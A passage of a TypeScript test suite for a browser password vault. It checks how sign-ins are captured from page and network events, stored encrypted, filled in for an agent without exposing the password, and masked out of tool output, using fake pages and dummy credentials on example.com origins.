/**
 * The vault as a whole, on a fake core and a fake page: what gets saved and when, how an agent signs in without the
 * page ever holding the password, and when agent calls are refused.
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import type { WebContents } from 'electron';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type {
  BrowserCoreApi,
  BrowserEvent,
  PageHookContext,
  RunMeta,
  TabInfo,
  ToolResult,
  VaultSealer,
} from '@process/services/workbarn/workspace/browser/types';
import { NETWORK_GRACE_MS, submissionForms } from '@process/services/workbarn/workspace/browser/vault/capture';
import {
  HOLDING_MESSAGE,
  LOCK_LIMIT_MS,
  LOCKED_MESSAGE,
} from '@process/services/workbarn/workspace/browser/vault/guard';
import {
  VAULT_ADOPT_FUNCTION,
  VAULT_FILL_FUNCTION,
  VAULT_UNFILL_FUNCTION,
  VAULT_WIPE_FUNCTION,
  VAULT_WORLD,
} from '@process/services/workbarn/workspace/browser/vault/pageScript';
import { setSay } from '@process/services/workbarn/workspace/browser/tools/phrases';
import { SECRET_MASK } from '@process/services/workbarn/workspace/browser/vault/scrubber';
import { encodeForBody, newPlaceholder } from '@process/services/workbarn/workspace/browser/vault/substitution';
import {
  CLIPBOARD_CLEAR_MS,
  createVault,
  parsePageMessage,
} from '@process/services/workbarn/workspace/browser/vault/Vault';
import { VAULT_FILE } from '@process/services/workbarn/workspace/browser/vault/VaultStore';

/** Reversible and never equal to the plain text, so a test can tell sealed bytes from plain ones. */
const xorSealer: VaultSealer = {
  seal: (plain) => Buffer.from(plain.map((byte) => byte ^ 0x5a)),
  unseal: (sealed) => Buffer.from(sealed.map((byte) => byte ^ 0x5a)),
};
const brokenSealer: VaultSealer = {
  seal: () => {
    throw new Error('Encryption is not available');
  },
  unseal: () => {
    throw new Error('Encryption is not available');
  },
};

const ORIGIN = 'https://shop.example.com';
const PASSWORD = 'S3cret!pass&word';
const FORM = { 'Content-Type': 'application/x-www-form-urlencoded' };
const JSON_TYPE = { 'content-type': 'application/json; charset=utf-8' };

type Listener = (method: string, params: unknown) => void;
type Notice = Omit<Extract<BrowserEvent, { type: 'notice' }>, 'type'>;
type Fill = {
  username: string;
  password: string;
  submit: boolean;
  stage: number;
  recipe: Record<string, unknown>;
  contextId: unknown;
};
type SiteRequest = {
  url: string;
  method?: string;
  postData?: string;
  headers?: Record<string, string>;
  /** The site's answer; none ⇒ the request stays unanswered. */
  status?: number;
  /** The event does not carry the body; it has to be asked for. */
  bodyOnRequest?: boolean;
};
type DomNode = {
  nodeName: string;
  backendNodeId?: number;
  shadowRootType?: string;
  children?: DomNode[];
  shadowRoots?: DomNode[];
};

const tabInfo = (id: string, groupId: string, url: string): TabInfo => ({
  id,
  groupId,
  url,
  title: '',
  loading: false,
  canGoBack: false,
  canGoForward: false,
  muted: true,
  audible: false,
  createdAt: 0,
  lastUsedAt: 0,
  asleep: false,
  active: true,
  placement: { kind: 'parked' },
});

/** A page as the vault sees it through the protocol, with a site behind it. */
class FakePage {
  readonly listeners = new Set<Listener>();
  readonly calls: Array<{ method: string; params: Record<string, unknown> }> = [];
  readonly fills: Fill[] = [];
  /** Values the vault took out of the page again: what it had filled (`unfill`), or a value it named (`wipe`). */
  readonly wipes: string[] = [];
  private inForm: string | undefined;
  readonly adopted: string[] = [];
  /** What the sites were sent, after anything the vault changed on the way. */
  readonly received: Array<{ url: string; body?: string }> = [];
  frames: Array<{ id: string; url: string }>;
  dom: DomNode = { nodeName: 'BODY' };
  binding = '';
  fetching = false;
  /** How the page reacts to a fill: the status it reports, and what it sends once the form is submitted. */
  onFill: (fill: Fill) => { status: string; send?: SiteRequest[]; after?: () => void } = () => ({ status: 'filled' });
  readonly context: PageHookContext;
  private readonly paused = new Map<string, (override: Record<string, unknown>) => void>();
  private readonly bodies = new Map<string, string>();
  private requests = 0;

  constructor(tabId: string, url: string, tab: () => TabInfo | undefined) {
    this.frames = [{ id: 'main', url }];
    this.context = {
      tabId,
      tab,
      send: this.send as unknown as PageHookContext['send'],
      onEvent: (listener) => {
        this.listeners.add(listener);
        return () => {
          this.listeners.delete(listener);
        };
      },
      webContents: {} as WebContents,
    };
  }

  get origin(): string {
    return new URL(this.frames[0].url).origin;
  }

  /** A protocol event of the page. */
  event(method: string, params: unknown): void {
    for (const listener of Array.from(this.listeners)) listener(method, params);
  }

  /** A message of the vault's page script. */
  emit(message: Record<string, unknown>, contextId: unknown = 1): void {
    this.event('Runtime.bindingCalled', {
      name: this.binding,
      payload: JSON.stringify(message),
      executionContextId: contextId,
    });
  }

  /** The user typed into the sign-in form (the script reports the field and what the form would send). */
  type(username: string, password: string, field = 1): void {
    this.emit({
      t: 'typed',
      k: field,
      v: password,
      o: this.origin,
      ...(password ? { s: { u: username, p: password, k: 'login', r: { page: `${this.origin}/login` } } } : {}),
    });
    this.emit({ t: 'state', pw: true, held: password !== '' });
  }

  /** The main frame shows a new document. */
  navigate(url: string): void {
    this.frames = [{ id: 'main', url }];
    this.event('Page.frameNavigated', { frame: { id: 'main', url } });
  }

  /** The page sends a request; resolves with what the site received. */
  async request(request: SiteRequest): Promise<{ url: string; body?: string }> {
    const id = `req-${++this.requests}`;
    const method = request.method ?? 'POST';
    const headers = request.headers ?? {};
    let { url, postData } = request;
    if (this.fetching) {
      const override = await new Promise<Record<string, unknown>>((resolve) => {
        this.paused.set(id, resolve);
        const carried = request.bodyOnRequest ? {} : { postData };
        if (postData !== undefined) this.bodies.set(id, postData);
        this.event('Fetch.requestPaused', {
          requestId: id,
          networkId: id,
          request: { url, method, headers, hasPostData: postData !== undefined, ...carried },
        });
      });
      if (typeof override.url === 'string') url = override.url;
      if (typeof override.postData === 'string') postData = Buffer.from(override.postData, 'base64').toString('utf8');
    }
    const sent = { url, body: postData };
    this.received.push(sent);
    if (postData !== undefined) this.bodies.set(id, postData);
    this.event('Network.requestWillBeSent', {
      requestId: id,
      request: {
        url,
        method,
        headers,
        hasPostData: postData !== undefined,
        ...(request.bodyOnRequest ? {} : { postData }),
      },
    });
    if (request.status === undefined) return sent;
    if (request.status >= 300 && request.status < 400) {
      this.event('Network.requestWillBeSent', {
        requestId: id,
        request: { url: `${new URL(url).origin}/after`, method: 'GET', headers: {} },
        redirectResponse: { status: request.status },
      });
    } else {
      this.event('Network.responseReceived', { requestId: id, response: { status: request.status } });
    }
    return sent;
  }

  private callFunction(params: Record<string, unknown>): unknown {
    const args = ((params.arguments as Array<{ value: unknown }> | undefined) ?? []).map((item) => item.value);
    if (params.functionDeclaration === VAULT_FILL_FUNCTION) {
      const fill: Fill = {
        username: String(args[0]),
        password: String(args[1]),
        submit: args[2] === true,
        stage: Number(args[3]),
        recipe: (args[4] ?? {}) as Record<string, unknown>,
        contextId: params.executionContextId,
      };
      this.fills.push(fill);
      const reaction = this.onFill(fill);
      if (reaction.status === 'filled') {
        this.inForm = fill.password;
        // The vault's own script sees the fill like any typing, and the submit like any sign-in.
        this.type(fill.username, fill.password, 7);
        if (fill.submit) {
          this.emit({ t: 'cred', u: fill.username, p: fill.password, k: 'login', o: this.origin, sure: true });
          setTimeout(() => {
            void Promise.all((reaction.send ?? []).map((request) => this.request(request))).then(reaction.after);
          }, 0);
        }
      }
      return { result: { value: { status: reaction.status } } };
    }
    if (params.functionDeclaration === VAULT_WIPE_FUNCTION) {
      this.wipes.push(String(args[0]));
      this.emit({ t: 'state', pw: true, held: false });
      return { result: { value: 1 } };
    }
    if (params.functionDeclaration === VAULT_UNFILL_FUNCTION) {
      if (this.inForm === undefined) return { result: { value: 0 } };
      this.wipes.push(this.inForm);
      this.inForm = undefined;
      this.emit({ t: 'state', pw: true, held: false });
      return { result: { value: 1 } };
    }
    if (params.functionDeclaration === VAULT_ADOPT_FUNCTION) {
      this.adopted.push(String(params.objectId));
      return { result: { value: true } };
    }
    return {};
  }

  readonly send = async (method: string, params: Record<string, unknown> = {}): Promise<unknown> => {
    this.calls.push({ method, params });
    switch (method) {
      case 'Runtime.addBinding':
        this.binding = String(params.name);
        return {};
      case 'Page.getFrameTree': {
        const [main, ...children] = this.frames;
        return { frameTree: { frame: main, childFrames: children.map((frame) => ({ frame })) } };
      }
      case 'Page.createIsolatedWorld':
        return { executionContextId: `ctx-${String(params.frameId)}` };
      case 'Page.reload':
        setTimeout(() => {
          this.navigate(this.frames[0].url);
          this.event('Page.loadEventFired', {});
        }, 50);
        return {};
      case 'Fetch.enable':
        this.fetching = true;
        return {};
      case 'Fetch.disable':
        this.fetching = false;
        for (const resume of this.paused.values()) resume({});
        this.paused.clear();
        return {};
      case 'Fetch.continueRequest': {
        const resume = this.paused.get(String(params.requestId));
        this.paused.delete(String(params.requestId));
        resume?.(params);
        return {};
      }
      case 'Fetch.getRequestPostData':
      case 'Network.getRequestPostData':
        return { postData: this.bodies.get(String(params.requestId)) };
      case 'Runtime.evaluate':
        return { result: { objectId: 'evaluated' } };
      case 'DOM.describeNode':
        return { node: this.dom };
      case 'DOM.resolveNode':
        return { object: { objectId: `node-${String(params.backendNodeId)}` } };
      case 'Runtime.callFunctionOn':
        return this.callFunction(params);
      default:
        return {};
    }
  };

  methods(): string[] {
    return this.calls.map((call) => call.method);
  }
}

let dir: string;
beforeEach(() => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'pai-vault-flow-'));
  vi.useFakeTimers();
});
afterEach(() => {
  vi.useRealTimers();
  fs.rmSync(dir, { recursive: true, force: true });
});

const filesIn = (folder: string): string[] => (fs.existsSync(folder) ? fs.readdirSync(folder) : []);
/** Lets queued work (promises, zero-delay timers) run, and time pass. */
const tick = (ms = 0): Promise<unknown> => vi.advanceTimersByTimeAsync(ms);
/** Waits for a tool call while fake time passes, so the tool's waits do not slow the test down. */
const call = async <T>(pending: Promise<T>): Promise<T> => {
  let done = false;
  const finished = pending.finally(() => {
    done = true;
  });
  while (!done) await vi.advanceTimersByTimeAsync(100);
  return finished;
};

function harness(sealer: VaultSealer | null = xorSealer) {
  const tabs = new Map<string, TabInfo>();
  const notices: Notice[] = [];
  const runs: RunMeta[] = [];
  const pages = new Map<string, FakePage>();
  const listeners: Array<(event: BrowserEvent) => void> = [];
  const clipboard = {
    text: '',
    readText: async (): Promise<string> => clipboard.text,
    writeText: async (text: string): Promise<void> => {
      clipboard.text = text;
    },
    clear: (): void => {
      clipboard.text = '';
    },
  };
  const navigate = vi.fn(async (tabId: string) => {
    const page = pages.get(tabId)!;
    page.navigate(page.frames[0].url);
    return tabs.get(tabId)!;
  });
  const core = {
    tab: (id: string) => tabs.get(id),
    tabs: () => [...tabs.values()],
    activeTab: (groupId: string) => [...tabs.values()].find((tab) => tab.groupId === groupId && tab.active),
    currentTab: (groupId: string) => [...tabs.values()].find((tab) => tab.groupId === groupId && tab.active),
    notice: (event: Notice) => notices.push(event),
    on: (listener: (event: BrowserEvent) => void) => {
      listeners.push(listener);
      return (): void => undefined;
    },
    navigate,
    run: async <T>(tabId: string, meta: RunMeta, operation: (page: never) => Promise<T>): Promise<T> => {
      runs.push(meta);
      const page = pages.get(tabId)!;
      tabs.set(tabId, { ...tabs.get(tabId)!, busy: { actor: meta.actor, label: meta.summary } });
      try {
        return await operation({ tabId, send: page.context.send, webContents: page.context.webContents } as never);
      } finally {
        tabs.set(tabId, { ...tabs.get(tabId)!, busy: undefined });
      }
    },
  } as unknown as BrowserCoreApi;
  const vault = createVault({ core, sealer: sealer ?? undefined, dataDir: dir, clipboard });

  const open = async (id: string, groupId: string, url: string): Promise<FakePage> => {
    tabs.set(id, tabInfo(id, groupId, url));
    const page = new FakePage(id, url, () => tabs.get(id));
    pages.set(id, page);
    await vault.hook.attach(page.context);
    return page;
  };
  /** A tool call the way the browser service makes it: guard first, then the tool, then the scrubber. */
  const invoke = async (name: string, args: Record<string, unknown>, groupId: string): Promise<ToolResult> => {
    const refused = vault.guard?.({ tool: name, args, groupId });
    if (refused) return { text: refused, isError: true };
    const tool = vault.tools().find((candidate) => candidate.name === name)!;
    const result = await tool.handler(args, { groupId });
    return { ...result, text: vault.scrub(result.text) };
  };
  const guard = (tool: string, args: Record<string, unknown> = {}, groupId = 'g1'): string | undefined =>
    vault.guard?.({ tool, args, groupId });
  const ipc = (op: string, payload: Record<string, unknown> = {}): unknown =>
    vault.ipc()[op](payload, {} as WebContents);
  const entries = (): Array<{ id: string; origin: string; username: string; usedAt: number }> =>
    (ipc('vault.list') as { entries: Array<{ id: string; origin: string; username: string; usedAt: number }> }).entries;
  const reveal = (username: string): string =>
    (ipc('vault.reveal', { id: entries().find((entry) => entry.username === username)!.id }) as { password: string })
      .password;
  const codes = (): string[] => notices.map((notice) => notice.code);
  const emitCore = (event: BrowserEvent): void => listeners.forEach((listener) => listener(event));
  return {
    vault,
    tabs,
    notices,
    runs,
    pages,
    open,
    invoke,
    guard,
    ipc,
    entries,
    reveal,
    codes,
    emitCore,
    clipboard,
    navigate,
  };
}

/** A harness with one saved sign-in (alice on ORIGIN) and its tab on the sign-in page, nothing pending. */
async function withSaved(password = PASSWORD) {
  const built = harness();
  const page = await built.open('t1', 'g1', `${ORIGIN}/login`);
  page.emit({ t: 'cred', u: 'alice', p: password, k: 'login', o: ORIGIN, sure: true });
  await tick(NETWORK_GRACE_MS);
  built.notices.length = 0;
  return { ...built, page };
}

describe('page hook', () => {
  it('installs the binding and the script in the isolated world only, also in loaded frames', async () => {
    const { open } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    const find = (method: string) => page.calls.find((entry) => entry.method === method)!.params;
    expect(find('Runtime.addBinding')).toMatchObject({ executionContextName: VAULT_WORLD });
    expect(String(find('Runtime.addBinding').name)).toMatch(/^__paiVault_[0-9a-f]{16}$/);
    expect(find('Page.addScriptToEvaluateOnNewDocument')).toMatchObject({ worldName: VAULT_WORLD });
    expect(find('Page.createIsolatedWorld')).toEqual({ frameId: 'main', worldName: VAULT_WORLD });
    expect(
      page.calls.some((entry) => entry.method === 'Runtime.evaluate' && entry.params.contextId === 'ctx-main')
    ).toBe(true);
    // Nothing of the Fetch domain is touched outside a sign-in.
    expect(page.methods().some((method) => method.startsWith('Fetch.'))).toBe(false);
  });

  it('drops malformed messages and messages of another binding', async () => {
    const { open, entries } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    expect(parsePageMessage('not json')).toBeNull();
    expect(parsePageMessage('{"t":"cred","u":1,"p":"x","o":"https://a.b"}')).toBeNull();
    expect(parsePageMessage(JSON.stringify({ t: 'cred', u: 'a', p: 'x'.repeat(2000), o: ORIGIN }))).toBeNull();
    expect(parsePageMessage(JSON.stringify({ t: 'cred', u: 'a', p: '', o: ORIGIN }))).toBeNull();
    expect(parsePageMessage(JSON.stringify({ t: 'typed', k: 1, v: 'x', s: { u: 'a' } }))).toEqual({
      t: 'typed',
      k: 1,
      v: 'x',
    });
    page.emit({ t: 'cred', u: 'alice', o: ORIGIN });
    page.emit({ t: 'nonsense' });
    page.event('Runtime.bindingCalled', {
      name: 'someone-else',
      payload: JSON.stringify({ t: 'cred', u: 'a', p: PASSWORD, o: ORIGIN }),
    });
    await tick(NETWORK_GRACE_MS);
    expect(entries()).toEqual([]);
  });
});

describe('saving what the user signs in with', () => {
  it('believes the page when the network shows nothing — after giving the network a moment', async () => {
    const { open, notices, entries, reveal, vault } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    page.emit({ t: 'cred', u: 'alice', p: PASSWORD, k: 'login', o: ORIGIN, sure: true });
    expect(entries()).toEqual([]);
    await tick(NETWORK_GRACE_MS);
    expect(notices).toEqual([
      {
        groupId: 'g1',
        tabId: 't1',
        level: 'info',
        code: 'vault.saved',
        params: { site: 'shop.example.com', account: 'alice' },
      },
    ]);
    page.emit({ t: 'cred', u: 'alice', p: PASSWORD, k: 'login', o: ORIGIN, sure: true });
    await tick(NETWORK_GRACE_MS);
    expect(notices).toHaveLength(1);
    // The verdict is forgotten after a while; a changed password is then an update.
    await tick(20_000);
    page.emit({ t: 'cred', u: 'alice', p: 'changed-pass-9', k: 'login', o: ORIGIN, sure: true });
    await tick(NETWORK_GRACE_MS);
    expect(notices[1]).toMatchObject({ code: 'vault.updated', params: { account: 'alice' } });
    expect(JSON.stringify(notices)).not.toContain(PASSWORD);
    expect(JSON.stringify(notices)).not.toContain('changed-pass-9');
    expect(entries()).toMatchObject([{ origin: ORIGIN, username: 'alice' }]);
    expect(reveal('alice')).toBe('changed-pass-9');
    expect(vault.scrub(`pw=changed-pass-9 old=${PASSWORD}`)).toBe(`pw=${SECRET_MASK} old=${SECRET_MASK}`);
    expect(
      filesIn(dir)
        .map((name) => fs.readFileSync(path.join(dir, name)).toString('latin1'))
        .join()
    ).not.toContain('changed-pass-9');
  });

  it('takes a request that carries the typed password for the sign-in, and its answer for the result', async () => {
    const { open, codes, entries, notices } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    page.type('alice', PASSWORD);
    expect(entries()).toEqual([]);
    // No submit button was recognised, no field went away: the request alone is the sign.
    const body = new URLSearchParams({ user: 'alice', pass: PASSWORD }).toString();
    await page.request({ url: `${ORIGIN}/session?next=%2F`, postData: body, headers: FORM, status: 302 });
    expect(codes()).toEqual(['vault.locked', 'vault.saved']);
    expect(notices[1].params).toEqual({ site: 'shop.example.com', account: 'alice' });
    expect(entries()).toMatchObject([{ username: 'alice' }]);
    // The page says "sure" afterwards as well: nothing more happens.
    page.emit({ t: 'cred', u: 'alice', p: PASSWORD, k: 'login', o: ORIGIN, sure: true });
    await tick(NETWORK_GRACE_MS);
    expect(codes()).toEqual(['vault.locked', 'vault.saved']);
  });

  it('does not save what the site turned down, however sure the page is', async () => {
    const { open, codes, entries, notices, reveal } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    page.type('alice', 'wrong-password');
    page.emit({ t: 'cred', u: 'alice', p: 'wrong-password', k: 'login', o: ORIGIN, sure: true });
    await page.request({
      url: `${ORIGIN}/api/login`,
      postData: JSON.stringify({ user: 'alice', password: 'wrong-password' }),
      headers: JSON_TYPE,
      status: 401,
    });
    await tick(NETWORK_GRACE_MS);
    // The form goes away after the failed attempt (the page re-renders): the page reports "sure" once more.
    page.emit({ t: 'cred', u: 'alice', p: 'wrong-password', k: 'login', o: ORIGIN, sure: true });
    await tick(NETWORK_GRACE_MS);
    expect(entries()).toEqual([]);
    expect(codes()).toEqual(['vault.locked', 'vault.notSaved']);
    expect(notices[1]).toMatchObject({ level: 'info', params: { site: 'shop.example.com', account: 'alice' } });
    expect(JSON.stringify(notices)).not.toContain('wrong-password');
    // The second try is right.
    page.type('alice', PASSWORD);
    await page.request({
      url: `${ORIGIN}/api/login`,
      postData: JSON.stringify({ user: 'alice', password: PASSWORD }),
      headers: JSON_TYPE,
      status: 200,
    });
    expect(codes()).toEqual(['vault.locked', 'vault.notSaved', 'vault.saved']);
    expect(reveal('alice')).toBe(PASSWORD);
  });

  it('recognises the password in JSON, in a Basic header, and in a body that has to be asked for', async () => {
    const tricky = 'p@ss "wörd" 100%';
    for (const request of [
      { url: `${ORIGIN}/a`, postData: JSON.stringify({ p: tricky }), headers: JSON_TYPE },
      {
        url: `${ORIGIN}/b`,
        method: 'GET',
        headers: { Authorization: `Basic ${Buffer.from(`alice:${tricky}`).toString('base64')}` },
      },
      {
        url: `${ORIGIN}/c`,
        postData: new URLSearchParams({ u: 'alice', p: tricky }).toString(),
        headers: FORM,
        bodyOnRequest: true,
      },
      { url: `${ORIGIN}/d?password=${encodeURIComponent(tricky)}`, method: 'GET' },
    ] satisfies SiteRequest[]) {
      const { open, entries, reveal } = harness();
      const page = await open('t1', 'g1', `${ORIGIN}/login`);
      page.type('alice', tricky);
      await page.request({ ...request, status: 200 });
      await tick();
      expect(entries(), request.url).toHaveLength(1);
      expect(reveal('alice')).toBe(tricky);
      fs.rmSync(path.join(dir, VAULT_FILE));
    }
    expect(submissionForms('a b&c')).toEqual(expect.arrayContaining(['a b&c', 'a%20b%26c', 'a+b%26c']));
  });

  it('saves the whole password, not what was in the field on the way', async () => {
    const { open, entries, reveal } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    for (const partial of ['hunter', 'hunter2', 'hunter22']) page.type('alice', partial);
    // Something unrelated goes out meanwhile.
    await page.request({ url: `${ORIGIN}/metrics`, postData: '{"event":"keypress"}', headers: JSON_TYPE, status: 204 });
    expect(entries()).toEqual([]);
    await page.request({ url: `${ORIGIN}/session`, postData: 'user=alice&pass=hunter22', headers: FORM, status: 200 });
    expect(reveal('alice')).toBe('hunter22');
    expect(entries()).toHaveLength(1);
  });

  it('never saves on a guess of the page alone, and falls back to the page when no answer comes', async () => {
    const { open, entries } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    // A click on some button, never confirmed: not a sign-in.
    page.emit({ t: 'cred', u: 'alice', p: PASSWORD, k: 'login', o: ORIGIN, sure: false });
    await tick(60_000);
    expect(entries()).toEqual([]);
    // A request went out but nobody answered (the page was left): the page's word decides.
    await page.request({ url: `${ORIGIN}/session`, postData: `p=${encodeURIComponent(PASSWORD)}`, headers: FORM });
    page.emit({ t: 'cred', u: 'alice', p: PASSWORD, k: 'login', o: ORIGIN, sure: true });
    await tick(NETWORK_GRACE_MS);
    expect(entries()).toEqual([]);
    page.event('Network.loadingFailed', { requestId: 'req-1', canceled: true });
    expect(entries()).toMatchObject([{ username: 'alice' }]);
  });

  it('does not look for short passwords on the network', async () => {
    const { open, entries } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    page.type('alice', '1234');
    await page.request({ url: `${ORIGIN}/time`, postData: '{"now":1234567}', headers: JSON_TYPE, status: 200 });
    expect(entries()).toEqual([]);
    page.emit({ t: 'cred', u: 'alice', p: '1234', k: 'login', o: ORIGIN, sure: true });
    expect(entries()).toMatchObject([{ username: 'alice' }]);
  });

  it('joins the account of step one with the password of step two (same site, same tab)', async () => {
    const { open, entries, pages, invoke } = harness();
    const page = await open('t1', 'g1', 'https://login.example.com/');
    const step = { page: 'https://login.example.com/', username: { name: 'identifier' }, submit: { id: 'next' } };
    page.emit({ t: 'user', u: 'alice@example.com', o: 'https://login.example.com', r: step });
    page.navigate('https://accounts.example.com/password');
    page.emit({
      t: 'cred',
      u: '',
      p: PASSWORD,
      k: 'login',
      o: 'https://accounts.example.com',
      r: { page: 'https://accounts.example.com/password', password: { name: 'pw' } },
      sure: true,
    });
    await tick(NETWORK_GRACE_MS);
    expect(entries()).toMatchObject([{ origin: 'https://accounts.example.com', username: 'alice@example.com' }]);
    // Another tab, or another site, does not inherit the account.
    const other = await open('t2', 'g1', 'https://elsewhere.org/');
    other.emit({ t: 'cred', u: '', p: 'elsewhere-pass', k: 'login', o: 'https://elsewhere.org', sure: true });
    page.emit({ t: 'cred', u: '', p: 'third-party-pass', k: 'login', o: 'https://unrelated.net', sure: true });
    await tick(NETWORK_GRACE_MS);
    expect(entries().find((entry) => entry.origin === 'https://elsewhere.org')?.username).toBe('');
    expect(entries().find((entry) => entry.origin === 'https://unrelated.net')?.username).toBe('');
    // How both steps were done comes back when an agent signs in.
    pages.get('t1')!.onFill = () => ({ status: 'none' });
    await call(invoke('browser_login', {}, 'g1'));
    expect(pages.get('t1')!.fills[0].recipe).toEqual({
      page: 'https://accounts.example.com/password',
      password: { name: 'pw' },
      first: step,
    });
  });

  it('does not record non-web pages, "never" sites, or anything while auto-save is off — but still scrubs', async () => {
    const { open, ipc, entries, codes, vault } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    for (const origin of ['file://', 'about:blank', 'chrome://settings', 'null']) {
      page.emit({ t: 'cred', u: 'alice', p: 'local-file-pass', k: 'login', o: origin, sure: true });
    }
    ipc('vault.settings.set', { neverSave: ['example.com'] });
    page.emit({ t: 'cred', u: 'alice', p: 'never-site-pass', k: 'login', o: ORIGIN, sure: true });
    ipc('vault.settings.set', { neverSave: [], autoSave: false });
    page.emit({ t: 'cred', u: 'alice', p: 'switched-off-pass', k: 'login', o: ORIGIN, sure: true });
    page.type('alice', 'switched-off-pass');
    await page.request({ url: `${ORIGIN}/s`, postData: 'p=switched-off-pass', headers: FORM, status: 401 });
    await tick(NETWORK_GRACE_MS);
    expect(entries()).toEqual([]);
    expect(codes().filter((code) => code !== 'vault.locked')).toEqual([]);
    expect(vault.scrub('never-site-pass switched-off-pass')).toBe(`${SECRET_MASK} ${SECRET_MASK}`);
    ipc('vault.settings.set', { autoSave: true });
    page.emit({ t: 'cred', u: 'alice', p: PASSWORD, k: 'login', o: ORIGIN, sure: true });
    await tick(NETWORK_GRACE_MS);
    expect(entries()).toMatchObject([{ username: 'alice' }]);
  });

  it('scrubs what is typed into a password field, per field', async () => {
    const { open, vault } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    page.emit({ t: 'typed', k: 1, v: 'hunter' });
    page.emit({ t: 'typed', k: 1, v: 'hunter22' });
    page.emit({ t: 'typed', k: 2, v: 'other-field' });
    page.emit({ t: 'held', k: 3, v: 'came-with-the-page' });
    expect(vault.scrub('hunter22 other-field came-with-the-page')).toBe(`${SECRET_MASK} ${SECRET_MASK} ${SECRET_MASK}`);
    expect(vault.scrub('"hunter22"')).toBe(`"${SECRET_MASK}"`);
  });

  it('stores nothing and warns once when encryption is missing', async () => {
    for (const sealer of [null, brokenSealer]) {
      const { open, notices, ipc, vault } = harness(sealer);
      const page = await open('t1', 'g1', `${ORIGIN}/login`);
      page.emit({ t: 'cred', u: 'alice', p: PASSWORD, k: 'login', o: ORIGIN, sure: true });
      page.emit({ t: 'cred', u: 'bob', p: 'bobs-pass', k: 'login', o: ORIGIN, sure: true });
      await tick(NETWORK_GRACE_MS);
      expect(notices).toEqual([
        { groupId: 'g1', tabId: 't1', level: 'warn', code: 'vault.unavailable', params: { reason: 'no-encryption' } },
      ]);
      expect(ipc('vault.status')).toEqual({ available: false, reason: 'no-encryption', count: 0, brokenFiles: 0 });
      expect(filesIn(dir)).toEqual([]);
      // Still never handed to an agent.
      expect(vault.scrub(PASSWORD)).toBe(SECRET_MASK);
    }
  });

  it('warns when the old vault file was set aside, and lets the user delete the backup', async () => {
    fs.writeFileSync(path.join(dir, VAULT_FILE), 'garbage');
    const { open, notices, ipc } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    page.emit({ t: 'cred', u: 'alice', p: PASSWORD, k: 'login', o: ORIGIN, sure: true });
    await tick(NETWORK_GRACE_MS);
    expect(notices.map((notice) => notice.code)).toEqual(['vault.unavailable', 'vault.saved']);
    expect(notices[0].params).toEqual({ reason: 'corrupt' });
    expect(ipc('vault.status')).toMatchObject({ available: true, reason: 'corrupt', count: 1, brokenFiles: 1 });
    expect(ipc('vault.broken.delete')).toEqual({ removed: 1 });
    expect(ipc('vault.status')).toEqual({ available: true, count: 1, brokenFiles: 0 });
    expect(filesIn(dir)).toEqual([VAULT_FILE]);
  });

  it('says so, once per site, when a site has as many accounts as the vault keeps', async () => {
    const { open, codes, notices, entries } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    for (let index = 0; index < 52; index++) {
      page.emit({ t: 'cred', u: `user-${index}`, p: `pw-${index}`, k: 'login', o: ORIGIN, sure: true });
    }
    expect(entries()).toHaveLength(50);
    expect(codes().filter((code) => code === 'vault.full')).toHaveLength(1);
    expect(notices.find((notice) => notice.code === 'vault.full')).toMatchObject({
      level: 'warn',
      params: { site: 'shop.example.com' },
    });
  });

  it('masks an account name that is itself a known password (typed into the wrong field)', async () => {
    const { open, notices, invoke, runs, pages } = harness();
    const page = await open('t1', 'g1', `${ORIGIN}/login`);
    page.emit({ t: 'cred', u: 'alice', p: PASSWORD, k: 'login', o: ORIGIN, sure: true });
    page.emit({ t: 'cred', u: PASSWORD, p: 'whatever-else', k: 'login', o: ORIGIN, sure: true });
    await tick(NETWORK_GRACE_MS);
    expect(notices[1].params).toEqual({ site: 'shop.example.com', account: SECRET_MASK });
    pages.get('t1')!.onFill = () => ({ status: 'none' });
    await call(invoke('browser_login', { account: PASSWORD }, 'g1'));
    expect(runs.at(-1)!.summary).toBe(`sign in as ${SECRET_MASK} (saved login)`);
    expect(JSON.stringify([notices, runs])).not.toContain(PASSWORD);
    // The same line in the interface language: the words change, the mask stays.
    setSay((key, params) => (key === 'signIn' ? `用保存的账号 ${params?.account} 登录` : ''));
    try {
      await call(invoke('browser_login', { account: PASSWORD }, 'g1'));
      await call(invoke('browser_login', { account: 'alice' }, 'g1'));
    } finally {
      setSay();
    }
    expect(runs.slice(-2).map((run) => run.summary)).toEqual([
      `用保存的账号 ${SECRET_MASK} 登录`,
      '用保存的账号 alice 登录',
    ]);
    expect(JSON.stringify(runs)).not.toContain(PASSWORD);
  });
});

describe('settings page requests', () => {
  it('lists without passwords, reveals one on request, and deletes', async () => {
    const { ipc, entries, vault } = await withSaved();
    expect(JSON.stringify(entries())).not.toContain(PASSWORD);
    expect(entries()[0]).not.toHaveProperty('recipe');
    expect(ipc('vault.reveal', { id: entries()[0].id })).toEqual({ password: PASSWORD });
    expect(() => ipc('vault.reveal', { id: 'nope' })).toThrow('Saved login not found.');
    const { id } = entries()[0];
    expect(ipc('vault.delete', { id })).toEqual({ removed: true });
    expect(ipc('vault.delete', { id })).toEqual({ removed: false });
    expect(entries()).toEqual([]);
    // A page may still show the deleted password.
    expect(vault.scrub(PASSWORD)).toBe(SECRET_MASK);
    expect(Object.keys(vault.ipc()).every((op) => op.startsWith('vault.'))).toBe(true);
  });

  it('copies a password in the main process and clears the clipboard again — unless it changed meanwhile', async () => {
    const { ipc, entries, clipboard } = await withSaved();
    const { id } = entries()[0];
    expect(await ipc('vault.copy', { id })).toEqual({ copied: true, clearsAfterMs: CLIPBOARD_CLEAR_MS });
    expect(clipboard.text).toBe(PASSWORD);
